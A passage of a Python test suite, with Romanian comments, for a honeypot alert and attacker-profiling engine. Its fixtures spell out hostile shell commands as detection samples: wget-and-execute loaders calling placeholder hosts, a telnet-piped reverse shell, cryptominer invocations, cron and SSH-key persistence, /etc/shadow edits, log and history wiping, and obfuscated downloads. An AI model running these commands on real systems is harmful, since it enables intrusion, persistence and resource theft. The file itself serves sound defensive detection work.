    summaries = [{"source_ip": f"198.51.100.{n}", "commands": cmds} for n, cmds in enumerate([a, b, c])]
    summaries.append({"source_ip": "192.0.2.1", "commands": ["cd /tmp", "wget http://x/y.sh", "sh y.sh"]})
    campaigns = correlate(summaries)
    assert [c["ips"] for c in campaigns] == [["198.51.100.0", "198.51.100.1", "198.51.100.2"]]
    assert campaigns[0]["reason_codes"] == ["same_script"]
    assert present_campaign(campaigns[0])["reasons"] == ["acelasi script (aceleasi comenzi, in aceeasi ordine)"]


def test_same_subnet_link():
    def seen(ip, minute, protocol="SSH", hour=10):
        return {"source_ip": ip, "protocol": protocol, "start": f"2026-12-07T{hour:02d}:{minute:02d}:00.000Z"}
    found = correlate([seen("203.0.113.5", 0), seen("203.0.113.77", 40), seen("203.0.113.90", 59, "HTTP"),
                       seen("198.51.100.5", 1)])
    assert [(c["ips"], c["reason_codes"]) for c in found] == [(["203.0.113.5", "203.0.113.77"], ["same_subnet"])]
    assert correlate([seen("203.0.113.5", 0), seen("203.0.113.77", 1, hour=11)]) == []   # 61 de minute
    # un sir de sesiuni la mai putin de o ora una de alta leaga si capetele
    chain = correlate([seen("203.0.113.1", 0), seen("203.0.113.2", 50), seen("203.0.113.3", 40, hour=11)])
    assert chain[0]["ips"] == ["203.0.113.1", "203.0.113.2", "203.0.113.3"]
    assert correlate([seen("2001:db8:0:1::5", 0), seen("2001:db8:0:1::99", 5)])[0]["size"] == 2   # IPv6: /64
    assert correlate([seen("2001:db8:0:1::5", 0), seen("2001:db8:0:2::5", 5)]) == []


def test_incidents_group_alerts():
    engine = Engine(SqliteStorage(":memory:", None, None), cache_seconds=0)
    start = datetime(2026, 12, 7, 10, 0, tzinfo=timezone.utc)
    ip = "203.0.113.50"
    scans = [full(event_type="port_scan", ip=ip, when=start + timedelta(seconds=n), protocol="TCP_RAW",
                  target_port=1000 + n) for n in range(30)]
    later = full(event_type="port_scan", ip=ip, when=start + timedelta(minutes=40), protocol="TCP_RAW")
    ssh = full(ip=ip, when=start + timedelta(seconds=5), credentials={"username": "root", "password": "root",
                                                                       "success": True})
    engine.ingest(scans + [later, ssh])
    found = engine.incidents()
    assert [(i["protocol"], i["alert_count"], i["severity"]) for i in found] == [
        ("TCP_RAW", 1, "LOW"), ("SSH", 1, "CRITICAL"), ("TCP_RAW", 30, "LOW")]
    assert found[2]["rules"] == ["port_probe"] and found[2]["techniques"] == ["T1046"]
    assert present_incident(found[1])["rule_labels"] == ["login reusit"]
    assert incidents([]) == []


def test_known_scanners_are_benign():
    assert known_scanner("167.94.138.120") == "censys"
    assert known_scanner("2602:80d:1003::5") == "censys"
    assert known_scanner("87.236.176.199") == "driftnet"
    assert known_scanner("8.8.8.8") is None and known_scanner("nu-e-ip") is None
    assert classify("167.94.138.120", 50) == ("benign", "censys")       # castiga si peste o alerta grava
    assert classify("203.0.113.5", 45) == ("malicious", None)
    assert classify("203.0.113.5", 2) == ("unknown", None)
    assert classify("203.0.113.5", 2, ["censys"]) == ("benign", "censys")   # se prezinta, n-a facut nimic
    assert classify("203.0.113.5", 45, ["censys"]) == ("malicious", None)   # User-Agent fals + atac

    engine = Engine(SqliteStorage(":memory:", None, None), cache_seconds=0)
    now = datetime(2026, 12, 7, 10, 0, tzinfo=timezone.utc)
    censys, other = "167.94.138.120", "203.0.113.5"
    engine.ingest([full(event_type="port_scan", ip=ip, when=now, protocol="TCP_RAW", target_port=port)
                   for ip in (censys, other) for port in range(20)])
    assert engine.blocklist() == [(other, 40)]                             # 20 x 2p, dar Censys nu
    profile = engine.attacker(censys)
    assert (profile["classification"], profile["actor"]) == ("benign", "censys")
    assert present_stages(profile)["classification_label"] == "benign (scaner cunoscut)"
    assert engine.attacker(other)["classification"] == "unknown"


def test_attacker_returns_after_long_pause():
    engine = Engine(SqliteStorage(":memory:", None, None), cache_seconds=0)
    first = datetime(2026, 8, 1, 10, 0, tzinfo=timezone.utc)
    ip = "203.0.113.60"
    events = [full(ip=ip, when=first + timedelta(seconds=n), session_id="a",
                   credentials={"username": "root", "password": pw, "success": False})
              for n, pw in enumerate(("xc3511", "vizxv", "888888"))]
    events.append(full(ip=ip, when=first + timedelta(days=95), session_id="b",
                       credentials={"username": "root", "password": "admin", "success": False}))
    engine.ingest(events)
    profile = engine.attacker(ip)
    assert "returned_after_pause" in profile["tags"] and profile["longest_pause_days"] == 95.0
    assert "iot_default_passwords" in profile["tags"]
    assert password_tags(["xc3511", "vizxv"]) == []                         # prea putine
    assert password_tags(["Tr0ub4dor", "correct-horse", "xc3511"]) == []
    engine.ingest([full(ip="198.51.100.3", when=first + timedelta(days=n), session_id=f"c{n}",
                        credentials={"username": "root", "password": "x", "success": False}) for n in range(3)])
    assert "returned_after_pause" not in engine.attacker("198.51.100.3")["tags"]   # o zi pauza


def test_nodes_and_downloads():
    summaries = [
        {"source_ip": "1.1.1.1", "node_id": "gw-ro", "protocol": "TELNET", "start": "2026-12-06T10:00:00.000Z",
         "downloads": ["http://198.51.100.7/bins/mirai.arm7", "http://198.51.100.7/bins/mirai.mips"],
         "script_hash": "abc"},
        {"source_ip": "1.1.1.1", "node_id": "gw-de", "protocol": "SSH", "start": "2026-12-07T10:00:00.000Z",
         "downloads": ["http://203.0.113.9/x.sh"]},
        {"source_ip": "2.2.2.2", "node_id": "gw-de", "protocol": "SSH", "start": "2026-12-07T11:00:00.000Z"},
    ]
    nodes = {node["node_id"]: node for node in compare_nodes(summaries)}
    assert nodes["gw-de"]["only_here_ips"] == 1 and nodes["gw-de"]["only_here_ip_examples"] == ["2.2.2.2"]
    assert nodes["gw-ro"]["only_here_ips"] == 0 and nodes["gw-ro"]["only_here_servers"] == ["198.51.100.7"]
    assert nodes["gw-ro"]["only_here_scripts"] == ["abc"] and nodes["gw-de"]["sessions"] == 2
    for url, kind in (("http://x/bins/mirai.arm7", "arm7"), ("http://x/sora.x86_64", "x86_64"), ("http://x/farm", "other"),
                      ("http://x/search", "other"), ("1.2.3.4/bins/k.mpsl", "mpsl"), ("http://x/a.sh", "shell_script"),
                      ("tftp://x/m-mips", "mips"), ("http://x/", "other"), ("http://[::1", "other")):
        assert file_kind(url) == kind, url
    assert downloads_by_kind(summaries) == {
        "days": [{"day": "2026-12-06", "kinds": {"arm7": 1, "mips": 1}},
                 {"day": "2026-12-07", "kinds": {"shell_script": 1}}],
        "total": {"arm7": 1, "mips": 1, "shell_script": 1}}


def test_metrics_for_prometheus():
    engine = Engine(SqliteStorage(":memory:", None, None), cache_seconds=0)
    now = datetime(2026, 12, 7, 10, 0, tzinfo=timezone.utc)
    engine.ingest([failed_login("203.0.113.5", n, now + timedelta(seconds=n)) for n in range(3)] + ["stricat"])
    text = metrics_text(engine.stats_dict(), engine.counters)
    assert 'honeypot_events_total{type="login_attempt"} 3' in text
    assert 'honeypot_alerts_total{severity="LOW"} 1' in text             # root, prima incercare
    assert "honeypot_receiver_rejected_total 1" in text and "honeypot_receiver_batches_total 1" in text
    line = re.compile(r'^[a-z_]+(\{[a-z_]+="(?:[^"\\]|\\.)*"(,[a-z_]+="(?:[^"\\]|\\.)*")*\})? \d+$')
    for row in text.splitlines():
        assert row.startswith("# ") or line.match(row), row
    tricky = dict(engine.stats_dict(), alerts_by_protocol={'a"b\\c\nd': 1})
    assert 'protocol="a\\"b\\\\c\\nd"} 1' in metrics_text(tricky, engine.counters)


def test_every_new_rule_is_complete():
    new_rules = ["hardware_discovery", "competitor_check", "credential_harvest", "sms_harvest", "password_change",
                 "attribute_change", "firewall_tamper", "lateral_movement", "honeypot_check", "honeypot_login",
                 "web_php_cgi", "distributed_brute_force", "cryptominer", "account_create", "boot_persistence",
                 "service_persistence", "persistence_check"]
    for rule in new_rules:
        assert technique_for(rule) is not None, rule
        assert recommend(rule) != DEFAULT_RECOMMENDATION, rule
        assert rule in RULE_LABELS or rule in REASON_TEMPLATES, rule
    import clustering
    import tags
    for _, tag in tags.USER_AGENT_TOOLS + tags.COMMAND_TOOLS + list(tags.KNOWN_BOT_USERS.items()):
        assert tag in TAG_LABELS, tag
    for tag in ("command_as_username", "fast_persistence", "human_like", "returned_after_pause",
                "iot_default_passwords"):
        assert tag in TAG_LABELS, tag
    assert all(code in FAMILY_LABELS for _, code in clustering.FAMILY_RULES)
    assert "same_script" in CAMPAIGN_REASONS and "same_subnet" in CAMPAIGN_REASONS


def test_persistence_needs_a_write():
    # doar citeste: recunoastere (6p), nu persistenta CRITICAL ca inainte
    for text in ("crontab -l", "crontab -l 2>/dev/null", "cat /etc/crontab", "ls -la /etc/cron.d/",
                 "cat /etc/rc.local", "cat ~/.ssh/authorized_keys", "grep root /etc/crontab > /tmp/x"):
        verdict = check_event(command(text))
        assert (verdict.rule, verdict.score) == ("persistence_check", 6), text
    # scrie: persistenta (45)
    for text, rule in (("(crontab -l; echo '* * * * * /tmp/x') | crontab -", "cron_persistence"),
                       ("crontab /tmp/c", "cron_persistence"), ("crontab -r", "cron_persistence"),
                       ("echo '* * * * * root /tmp/x' >> /etc/crontab", "cron_persistence"),
                       ("cat x > /etc/cron.d/bot 2>/dev/null", "cron_persistence"),
                       ("echo k >> ~/.ssh/authorized_keys", "ssh_key_persistence"),
                       ("chattr -ia .ssh/authorized_keys", "ssh_key_persistence"),
                       ("echo /tmp/x >> /etc/rc.local", "boot_persistence"),
                       ("cp bot /etc/init.d/bot", "boot_persistence"), ("update-rc.d bot defaults", "boot_persistence"),
                       ("sudo systemctl enable bot", "service_persistence"),
                       ("wget -O /etc/systemd/system/x.service http://a/x", "service_persistence")):
        verdict = check_event(command(text))
        assert (verdict.rule, verdict.score) == (rule, 45), text
    # ruleaza un script din init.d (nu scrie unul nou): nu e persistenta
    assert check_persistence("/etc/init.d/iptables stop").rule is None
    assert check_event(command("systemctl status sshd")).rule is None
    for rule in ("boot_persistence", "service_persistence", "persistence_check"):
        assert technique_for(rule) is not None and recommend(rule) != DEFAULT_RECOMMENDATION, rule
    # etapa "persistence" a sesiunii: aceeasi verificare
    def stages(text):
        later = {**command(text), "session_id": "s1", "timestamp": "2026-11-17T10:00:05.000Z"}
        return session_summary("s1", [login("root", "root", True, 0), later])["stages"]
    assert "commands" in stages("crontab -l")
    assert "persistence" not in stages("crontab -l")
    assert "persistence" in stages("echo x | crontab -")
    assert "persistence" in stages("systemctl enable bot")


def test_miners_and_new_accounts():
    for text in ("./xmrig -o stratum+tcp://pool.example:3333 -u wallet", "nohup ./minerd &",
                 "/tmp/.x/kworker --donate-level 1 -o pool:443", "cd /tmp && ./cpuminer -a sha256d"):
        verdict = check_event(command(text))
        assert (verdict.rule, severity(command(text))) == ("cryptominer", "CRITICAL"), text
    # opreste minerul altuia: competitor, nu miner
    assert check_event(command("pkill -f xmrig")).rule == "competitor_check"
    assert check_event(command("ps aux | grep xmrig")).rule == "competitor_check"
    for text in ("useradd -o -u 0 -g 0 -M sys", "sudo adduser backup", "/usr/sbin/useradd x"):
        assert check_event(command(text)).rule == "account_create", text
    assert check_event(command("cat /etc/passwd | grep useradd")).rule == "read_passwd"   # doar un cuvant
    assert check_event(command("usermod -aG sudo x")).rule == "password_change"
    assert check_event(command("ftpget 1.2.3.4 bot bot")).rule == "download_command"
    assert technique_for("cryptominer")[0] == "T1496" and technique_for("account_create")[0] == "T1136.001"


def test_variables_are_expanded():
    assert unobfuscate("a=wg;b=et;$a$b http://x") == "a=wg;b=et;wget http://x"
    assert unobfuscate("a=wg;b=${a}et;$b x") == "a=wg;b=wget;wget x"            # doua treceri
    assert unobfuscate("a='cu';b=\"rl\";${a}${b} -s x|sh") == "a=cu;b=rl;curl -s x|sh"
    assert unobfuscate("cd $HOME; ls $1") == "cd $HOME; ls "                     # nedefinita: ramane
    verdict = check_event(command("a=wg;b=et;$a$b http://203.0.113.5/x"))
    assert verdict.rule == "download_command" and verdict.details["decoded"] is True
    hidden = check_event(command("u=c;v=url;$u$v -s 203.0.113.5|s$IFS"))
    assert hidden.rule == "download_command"
    # o valoare folosita de 10.000 de ori nu umfla textul peste MAX_GROWTH
    text = "a=" + "x" * 200 + ";" + "$a" * 10000
    assert len(expand_variables(text)) <= len(text) + MAX_GROWTH


def test_ipv6_zone_is_rejected():
    good = full(ip="2001:db8::1")
    assert validate_event(good)[1] is None
    assert validate_event(full(ip="fe80::1%eth0")) == (None, "bad:source_ip")
    # randuri vechi, salvate inainte de validare: nu ajung in firewall
    ips = [("fe80::1%eth0", 60), ("203.0.113.9", 50), ("2001:db8::1", 45), ("nu-e-ip", 40)]
    assert format_blocklist(ips) == "203.0.113.9\n2001:db8::1"
    assert "%" not in format_blocklist(ips, "nftables") and "fe80" not in format_blocklist(ips, "fail2ban")


def test_session_score():
    def alerts(session, *rules_and_points):
        return [{"session_id": session, "rule": rule, "score": points,
                 "timestamp": "2026-11-17T10:00:00Z", "alert_id": f"{session}-{n}"}
                for n, (rule, points) in enumerate(rules_and_points)]
    # whoami de 8 ori: suma ar fi 48 (CRITICAL), sesiunea e LOW
    assert session_score(alerts("s", *[("user_discovery", 6)] * 8)) == 6
    # regulile mici se aduna o singura data si raman cel mult HIGH
    small = alerts("s", ("user_discovery", 6), ("system_discovery", 6), ("hardware_discovery", 8),
                   ("busybox_probe", 8), ("read_passwd", 25), ("read_passwd", 25))
    assert session_score(small) == 44 and score_to_severity(44) == "HIGH"
    assert session_score(alerts("s", ("login_success", 45))) == 25                    # HIGH, nu CRITICAL
    assert session_score(alerts("s", ("brute_force", 50))) == 44
    assert session_score(alerts("s", ("reverse_shell", 50), ("login_success", 45))) == 50
    assert session_score(alerts("s", ("download_attempt", 40), ("make_executable", 20))) == 45
    # tarpit: 13 atingeri, fiecare alta conexiune -> LOW, nu HIGH ca suma (26)
    probes = [alert for n in range(13) for alert in alerts(f"p{n}", ("port_probe", 2))]
    assert worst_session(probes)[0] == 2 and sum(a["score"] for a in probes) == 26
    # scorul IP-ului = cea mai grava sesiune; sesiunile vechi expira
    mixed = alerts("old", ("reverse_shell", 50)) + alerts("new", ("user_discovery", 6))
    mixed[0]["timestamp"] = "2026-09-01T10:00:00Z"
    assert worst_session(mixed) == (50, "old")
    assert worst_session(mixed, since=datetime(2026, 10, 18, tzinfo=timezone.utc)) == (6, "new")
    assert worst_session([]) == (0, None)
    # in fisa atacatorului
    profile = attacker_profile("1.2.3.4", [], mixed, {"count": 2, "score": 56, "max_score": 50, "rules": []},
                               now=datetime(2026, 11, 17, tzinfo=timezone.utc))
    assert (profile["session_score"], profile["session_severity"], profile["worst_session_id"]) == (6, "LOW", "new")
    assert profile["overall_severity"] == "CRITICAL"   # suma ramane la fel (blocklist-ul din baza)


def test_command_counts():
    start = datetime(2026, 11, 17, 10, 0, tzinfo=timezone.utc)
    events = [full(credentials={"username": "root", "password": "root", "success": True}, when=start)]
    events += [full(event_type="command_exec", when=start + timedelta(seconds=n),
                    payload_details={"command": "cd  /tmp" if n % 2 else "id"}) for n in range(1, 81)]
    events += [full(event_type="command_exec", when=start + timedelta(seconds=100 + n),
                    payload_details={"command": f"echo {n}"}) for n in range(150)]
    summary = session_summary("s", events)
    counts = summary["command_counts"]
    assert counts["id"] == 40 and counts["cd /tmp"] == 40 and len(counts) == COUNT_LIMIT
    assert summary["command_count"] == 230


def test_one_command_many_rules():
    verdict = check_event(command("cd /tmp; wget http://198.51.100.1/x.arm7; chmod +x x.arm7; ./x.arm7",
                                  "http://198.51.100.1/x.arm7"))
    assert verdict.rule == "download_attempt"
    assert verdict.details["also"] == ["make_executable", "download_command"]
    # in scorul pe sesiune: descarcare + executabil, din aceeasi alerta = CRITICAL
    alert = {"session_id": "s", "rule": verdict.rule, "score": verdict.score, "details": verdict.details}
    assert session_score([alert]) == 45
    assert "also" not in check_event(command("uname -a")).details
    view = alert_view(build_alert(command("wget x; chmod +x x"), check_event(command("wget x; chmod +x x"))),
                      command("wget x; chmod +x x"))
    assert view["alert_reason"] == "descarcare (wget): wget x; chmod +x x"


def test_report_and_threshold_tuning():
    import tune_thresholds
    from reports import cell
    start = datetime(2026, 11, 17, 10, 0, tzinfo=timezone.utc)
    root = {"username": "root", "password": "root", "success": True}
    bot = [full(ip="203.0.113.7", when=start, credentials=root),
           full(event_type="command_exec", ip="203.0.113.7", when=start + timedelta(seconds=1),
                payload_details={"command": "cd /tmp; wget http://198.51.100.1/x.arm7; chmod +x x.arm7",
                                 "extracted_url": "http://198.51.100.1/x.arm7"})]
    curious = [full(event_type="command_exec", ip="198.51.100.50", when=start + timedelta(seconds=n),
                    payload_details={"command": "whoami"}) for n in range(8)]
    with tempfile.TemporaryDirectory() as folder:
        journal = os.path.join(folder, "received_events.jsonl")
        with open(journal, "w", encoding="utf-8") as f:
            for event in bot + curious + [bot[0]]:          # o linie dublata (lot retrimis)
                f.write(json.dumps(event) + "\n")
            f.write("{stricat\n")
        result = tune_thresholds.analyze(tune_thresholds.read_journal(journal))
    assert result["events"] == 10 and result["alerts"] == 10 and result["sessions"] == 2
    # whoami x8: suma 48 = CRITICAL, sesiunea 6 = LOW; botul: login (25) + descarca-si-ruleaza (45)
    assert result["ips_by_sum"]["CRITICAL"] == 2
    assert result["ips_by_worst_session"] == {"CRITICAL": 1, "HIGH": 0, "MEDIUM": 0, "LOW": 1}
    assert result["critical_sessions_percent"] == 50.0
    assert result["blocklist_now"] == 2 and result["blocklist_by_session"] == 1
    assert dict(result["rules_in_critical_sessions"]) == {"login_success": 1, "download_attempt": 1,
                                                          "make_executable": 1, "download_command": 1}

    engine = Engine(SqliteStorage(":memory:", None, None), cache_seconds=0)
    engine.ingest(bot + curious)
    report = engine.report()
    assert report.startswith("# Raport honeypot") and "| regula | alerte |" in report
    assert "| afla cu ce cont a intrat | 8 |" in report and "IP-uri in blocklist: **2**" in report
    assert cell("a|b\nc`d") == "a\\|b c'd"   # textul atacatorului nu strica tabelul


def test_offline_reputation_lists():
    import time
    import reputation
    from reputation import Reputation, parse_line
    from texts import terminal_safe
    assert parse_line("1.2.3.0/24 ; SBL123") == (4, 16909056, 16909311)
    assert parse_line("1.2.3.4-1.2.3.9")[1:] == (16909060, 16909065) and parse_line("1.2.3.9-1.2.3.4") is None
    assert parse_line("# FireHOL") is None and parse_line("nu e ip") is None
    assert parse_line("0.0.0.0/0") is None and parse_line("224.0.0.0/3") is None   # prea larg: greseala in lista
    with tempfile.TemporaryDirectory() as folder:
        def write(name, text):
            with open(os.path.join(folder, name), "w", encoding="utf-8") as handle:
                handle.write(text)
        write("firehol_level1.netset", "# FireHOL\n45.155.205.0/24\n10.0.0.0/8\n2a01:4f8:c0c::/48\n")
        write("blocklist_de.txt", "45.155.205.233\n80.82.77.33   # raportat si el\n")
        write("scanner-shodan.txt", "80.82.77.33\n")
        write("NU MERGE.txt", "8.8.8.8\n")
        write("notite.md", "8.8.8.8\n")
        changes = []
        lists = Reputation(folder, recheck=0, on_change=lambda: changes.append(1))
        lists.load()
        assert lists.status() == {"lists": 2, "scanners": 1, "entries": 6}
        assert lists.check("45.155.205.233") == {"listed_in": ["blocklist_de", "firehol_level1"], "actor": None}
        assert lists.check("80.82.77.33") == {"listed_in": ["blocklist_de"], "actor": "shodan"}
        assert lists.check("2a01:4f8:c0c::5")["listed_in"] == ["firehol_level1"]
        assert lists.check("8.8.8.8") == {"listed_in": [], "actor": None}
        assert lists.check("10.1.2.3") is None and lists.check("nu e ip") is None   # doar IP-uri de pe internet
        # fisierul schimbat se reciteste singur, pe un fir separat
        write("blocklist_de.txt", "8.8.8.8\n")
        lists.refresh()
        for _ in range(500):
            if not lists.loading:
                break
            time.sleep(0.01)
        assert lists.check("8.8.8.8")["listed_in"] == ["blocklist_de"] and len(changes) == 2

        # in engine: scanerul din scanner-shodan.txt e "benign" si iese din blocklist
        engine = Engine(SqliteStorage(":memory:", None, None), cache_seconds=0)
        when = datetime(2026, 12, 7, 10, 0, tzinfo=timezone.utc)
        root = {"username": "root", "password": "root", "success": True}
        engine.ingest([full(ip=ip, when=when, credentials=root) for ip in ("45.155.205.233", "80.82.77.33", "192.168.1.9")])
        assert [ip for ip, _ in engine.blocklist()] == ["45.155.205.233", "80.82.77.33", "192.168.1.9"]
        engine.reputation = Reputation(folder, on_change=engine.lists_changed)
        engine.reputation.load()
        assert [ip for ip, _ in engine.blocklist()] == ["45.155.205.233", "192.168.1.9"]
        profile = engine.attacker("80.82.77.33")
        assert (profile["classification"], profile["actor"]) == ("benign", "shodan")
        assert engine.attacker("45.155.205.233")["reputation"] == {"listed_in": ["firehol_level1"], "actor": None}
        assert engine.attacker("192.168.1.9")["reputation"] is None

    # fara liste si fara baza ASN: nimic de spus; cu ASN, retelele Censys / Shadowserver sunt cercetare
    saved = reputation.asn_available, reputation.asn_lookup
    try:
        reputation.asn_available = lambda: False
        assert Reputation(os.path.join(folder, "lipsa")).check("8.8.8.8") is None
        reputation.asn_available = lambda: True
        reputation.asn_lookup = lambda ip: {"asn": 398324, "as_org": "CENSYS-ARIN-01"}
        assert Reputation(os.path.join(folder, "lipsa")).check("8.8.8.8") == {"listed_in": [], "actor": "censys"}
    finally:
        reputation.asn_available, reputation.asn_lookup = saved

    # textul atacatorului nu ajunge cu ESC / \r / bidi in docker logs
    assert terminal_safe("wget x\x1b]0;pwned\x07\r\u202e") == "wget x\\x1b]0;pwned\\x07\\r\\u202e"
    assert terminal_safe("a" * 400) == "a" * 300 + "..."


def storage_order(attack, tricky, other_format):
    """Ordinea in care engine-ul le-a salvat, cu event_id-urile date de validare."""
    return [validate_event(e)[0] for e in attack + [tricky, other_format]]


def test_tool_checks_are_not_downloads():
    # din sesiuni Telnet reale (shell-attack-evolution-dataset, 2024): botul intreaba ce unelte exista
    probe = r'(/bin/busybox wget --help||wget --help)&&echo -e "\x57\x47\x45\x54"||(/bin/busybox ftpget --help||ftpget --help)'
    assert check_event(command(probe)).rule != "download_command"
    assert check_event(command("which wget curl tftp")).rule != "download_command"
    assert check_event(command("command -v wget")).rule != "download_command"
    assert check_event(command("tftp; wget; /bin/busybox TIEES")).rule != "download_command"
    assert not is_download("tftp; wget; /bin/busybox TIEES", {})
    assert check_event(command("cd /tmp; wget 1.2.3.4/x")).rule == "download_command"
    assert check_event(command("wget --help; busybox wget 1.2.3.4/x")).rule == "download_command"
    assert check_event(command('echo "wget 1.2.3.4/x" | sh')).rule == "download_command"
    assert check_event(command("for a in x y; do wget 1.2.3.4/$a; done")).rule == "download_command"
    assert not is_download(probe, {}) and is_download("busybox wget 1.2.3.4/x", {})


def test_cowrie_import():
    from cowrie_import import Converter, convert_files
    cowrie = [
        {"eventid": "cowrie.session.connect", "session": "a1b2", "src_ip": "45.1.2.3", "src_port": 40000,
         "dst_port": 23, "protocol": "telnet", "timestamp": "2024-03-01T10:00:00.123456Z"},
        {"eventid": "cowrie.login.success", "session": "a1b2", "src_ip": "45.1.2.3", "username": "root",
         "password": "vizxv", "timestamp": "2024-03-01T10:00:01.000000Z"},
        {"eventid": "cowrie.command.input", "session": "a1b2", "src_ip": "45.1.2.3",
         "input": "cd /tmp; wget http://1.2.3.4/x.sh; sh x.sh", "timestamp": "2024-03-01T10:00:02Z"},
        {"eventid": "cowrie.session.closed", "session": "a1b2", "src_ip": "45.1.2.3", "timestamp": "2024-03-01T10:00:03Z"},
    ]
    converter = Converter()
    connect, login, cmd, closed = [converter.convert(record) for record in cowrie]
    assert connect is None and closed is None
    assert login["protocol"] == "TELNET" and login["session_id"] == "a1b2"
    assert login["credentials"] == {"username": "root", "password": "vizxv", "success": True}
    assert cmd["payload_details"]["extracted_url"] == "http://1.2.3.4/x.sh"
    assert cmd["timestamp"] == "2024-03-01T10:00:02.000Z"
    assert all(validate_event(event)[1] is None for event in (login, cmd))

    tshark = {"info": "userlogin", "tshark": "login attempt [b'root'/b\"it's\"] failed", "src_host": "103.71.21.178",
              "src_port": "51243", "dst_port": "23", "protocol": "telnet", "timestamp": "2024-03-01 16:50:49.045123"}
    failed = converter.convert(tshark)
    assert failed["credentials"] == {"username": "root", "password": "it's", "success": False}
    same = converter.convert(dict(tshark, info="command.input", tshark="uname -a"))
    assert same["session_id"] == failed["session_id"] and same["payload_details"]["command"] == "uname -a"
    assert converter.convert({"info": "userlogin", "tshark": "stricat", "timestamp": "2024-03-01 10:00:00"}) is None
    assert converter.convert({"eventid": "cowrie.command.input", "timestamp": "stricat"}) is None

    with tempfile.TemporaryDirectory() as folder:
        path = os.path.join(folder, "cowrie.json")
        with open(path, "w", encoding="utf-8") as f:
            for record in cowrie:
                f.write(json.dumps(record) + "\n")
            f.write("{stricat\n")
            f.write(json.dumps({"eventid": "cowrie.login.success", "src_ip": "nu-e-ip",
                                "timestamp": "2024-03-01T10:00:00Z"}) + "\n")
        assert [event["event_type"] for event in convert_files([path])] == ["login_attempt", "command_exec"]


def test_journey_typology():
    from journey import RULE_MOVES, MOVES, assess
    from filters import PERSISTENCE_RULES
    from texts import MOVE_LABELS
    h = "198.51.100.9"
    # scenariile atacatorului (simularea red team): fiecare lista = comenzile unui IP, din toate sesiunile lui
    cases = [
        ([f"cd /tmp || cd /var/run; wget http://{h}/bins.sh; chmod 777 bins.sh; sh bins.sh"], "botnet_loader", "CRITICAL"),
        ([f"cd /tmp; wget -qO- http://{h}/x.sh | sh"], "botnet_loader", "CRITICAL"),
        ([f"cd /tmp; wget http://{h}/x", "cd /tmp; chmod +x x; ./x"], "botnet_loader", "CRITICAL"),
        ([f"cd /tmp; $(echo vfds | tr a-y b-z) {h}/x -O k; sh k"], "botnet_loader", "CRITICAL"),
        (["echo '::respawn:/tmp/kworker' >> /etc/inittab"], "persistence", "CRITICAL"),
        (["cd /tmp; ./kworker -o 203.0.113.5:3333 -u 48ab9fQ -p x -k --cpu-max-threads-hint=75 &"],
         "cryptominer", "CRITICAL"),
        (["telnet 203.0.113.5 4444 | /bin/sh | telnet 203.0.113.5 4445"], "remote_control", "CRITICAL"),
        (["sed -i 's/^root:[^:]*:/root:$1$xyz$abcdefgh:/' /etc/shadow"], "persistence", "CRITICAL"),
        (["killall -9 syslogd klogd; ln -sf /dev/null ~/.ash_history; export HISTSIZE=0"], "covers_tracks", "HIGH"),
        (["export histsize=0"], "covers_tracks", "HIGH"),   # command_counts e cu litere mici
        (["killall -9 mirai sora kinsing; pkill -f xmrig"], "competitor_killer", "HIGH"),
        (["cat /etc/hostapd.conf"], "data_thief", "HIGH"),
        (["whoami"] * 8, "recon", "LOW"),
        (["cd /tmp", "ls -la"], "no_goal", "LOW"),
        # Telnet real (2024): amprenta masinii, verificarea uneltelor, loader-ul care scrie binarul cu echo
        (["enable", "system", "shell", "sh", "/bin/busybox ECCHI", r'echo -e "\x6b\x61\x6d\x69"'], "recon", "LOW"),
        ([r'(/bin/busybox wget --help||wget --help)&&echo -e "\x57\x47\x45\x54"'], "recon", "LOW"),
        # backtick-ul din bucla nu ascunde nimic, nici octetul \x60 (`) din binarul scris cu echo
        (["for p in `cat /proc/mounts|grep tmpfs|cut -d ' ' -f 2`;do cat $SHELL >$p/.a&&cd $p;rm .a;done",
          r"/bin/busybox echo -en '\x6b\x00\x60\x69' > .s"], "recon", "LOW"),
        ([r"echo -ne '\x7f\x45\x4c\x46\x01\x01\x01' > .f", "./.f telnet.x86"], "botnet_loader", "CRITICAL"),
    ]
    for commands, kind, level in cases:
        result = assess(commands)
        assert (result["type"], result["typology_severity"]) == (kind, level), (commands, result)
        assert result["severity"] == max(result["rules_severity"], level, key=["NONE", "LOW", "MEDIUM", "HIGH",
                                                                                 "CRITICAL"].index)
    # whoami x8: regulile vechi, fara login si fiecare o data, dau tot LOW
    assert assess(["whoami"] * 8)["rules_severity"] == "LOW"
    assert assess([f"cd /tmp; wget http://{h}/x; chmod +x x; ./x"])["moves"] == ["get", "run"]
    # o regula redenumita in filters.py nu trebuie sa dispara in tacere din parcurs
    known = ({rule for _, _, rule in COMMAND_PATTERNS + COMMAND_WORDS + COMMAND_NAMES} | PERSISTENCE_RULES
             | {"persistence_check", "competitor_check", "honeytoken_read", "download_attempt"})
    assert set(RULE_MOVES) <= known and set(RULE_MOVES.values()) <= set(MOVES) == set(MOVE_LABELS)


def test_journey_hybrid_and_training():
    import label_journeys
    from journey import hybrid_level, fit_table, labeled_levels, level_of, load_weights
    assert hybrid_level(1, 4) == 4 and hybrid_level(3, 1) == 3     # fara tabel: cel mai mare dintre cele doua
    assert hybrid_level(2, 1, {"table": {"2,1": 1}}) == 1 and hybrid_level(2, 3, {"table": {"2,1": 1}}) == 3
    assert [level_of(x) for x in ("high", 4, "2", "", "foarte", 9)] == [3, 4, 2, None, None, None]
    table, counts = fit_table([(2, 1, 1)] * 4 + [(2, 1, 2)] * 2 + [(0, 4, 4)] * 2, min_samples=5)
    assert table == {"2,1": 1} and counts["0,4"] == [0, 0, 0, 0, 2]

    # whoami = LOW (6p); whoami + uname = MEDIUM (12p); tipologia: recunoastere (LOW) la amandoua
    rows = ([{"commands": ["whoami", "uname -a"], "label": "LOW"}] * 3 + [{"commands": ["whoami"], "label": "none"}] * 3
            + [{"commands": [], "label": "HIGH"}, {"commands": ["id"], "label": ""}])
    assert len(labeled_levels(rows)) == 6
    with tempfile.TemporaryDirectory() as folder:
        labeled = os.path.join(folder, "etichetate.jsonl")
        out = os.path.join(folder, "journey_weights.json")
        with open(labeled, "w", encoding="utf-8") as f:
            for row in rows:
                f.write(json.dumps(row) + "\n")
            f.write("{stricat\n")
        assert label_journeys.train_file(labeled, out, min_samples=3) == 0
        weights = load_weights(out)
        assert weights["samples"] == 6 and weights["table"] == {"1,1": 0, "2,1": 1}
        assert hybrid_level(2, 1, weights) == 1
        for bad in ("{stricat", json.dumps({"table": {"9,1": 2}}), json.dumps({"table": {"1,1": True}}),
                    json.dumps({"table": []}), json.dumps([1, 2])):
            with open(out, "w", encoding="utf-8") as f:
